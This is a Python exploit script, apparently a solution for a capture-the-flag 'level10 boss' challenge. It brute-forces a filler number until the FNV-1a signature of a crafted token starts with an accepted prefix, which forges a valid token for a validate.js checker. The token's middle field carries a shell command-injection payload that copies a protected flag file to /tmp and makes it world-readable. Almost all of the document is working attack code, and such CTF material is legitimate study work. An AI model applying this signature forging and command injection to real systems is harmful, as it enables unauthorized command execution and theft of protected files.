#!/usr/bin/env python3
"""
level10 boss — find a valid token for validate.js.

validate.js accepts a token shaped as:   v1:<field1>:<signature>
  - field0 must be "v1"
  - there must be exactly 3 fields (split on ':'), so field1 contains NO ':'
  - field1 is concatenated into a shell command run by std.popen() as flag10
    -> field1 is our command-injection point
  - signature must equal FNV-1a(field1) rendered as 8 lowercase hex chars
  - the signature's first 2 chars must be fc / d0 / a4, otherwise dispatch()
    finds no handler (fc->logger, d0->systemctl, a4->ping; all three popen a shell)

field1 is injection + a trailing " #<N>" shell comment used as tunable filler.
We brute-force N until FNV-1a(field1) starts with an accepted prefix.
"""

ACCEPTED = ("fc", "d0", "a4")
HANDLER = {"fc": "logger", "d0": "systemctl", "a4": "ping"}

# the injection: break out, copy the flag world-readable, then comment out the rest.
# NOTE: field1 must not contain ':'  -> we use no ':' anywhere here.
PREFIX = "; cat /home/flag10/.flag > /tmp/flag10.txt ; chmod 666 /tmp/flag10.txt ; #"


def fnv1a_32(s: str) -> int:
    h = 0x811C9DC5                      # FNV offset basis (32-bit)
    for b in s.encode():
        h ^= b
        h = (h * 0x01000193) & 0xFFFFFFFF   # FNV prime, keep 32 bits
    return h


def main() -> None:
    for n in range(0, 100000):
        field1 = PREFIX + str(n)
        sig = "%08x" % fnv1a_32(field1)
        if sig[:2] in ACCEPTED:
            token = "v1:%s:%s" % (field1, sig)
            print("N           =", n)
            print("field1      =", field1)
            print("signature   =", sig, "->", HANDLER[sig[:2]], "handler")
            print("TOKEN       =", token)
            return
    print("no signature found in range")


if __name__ == "__main__":
    main()
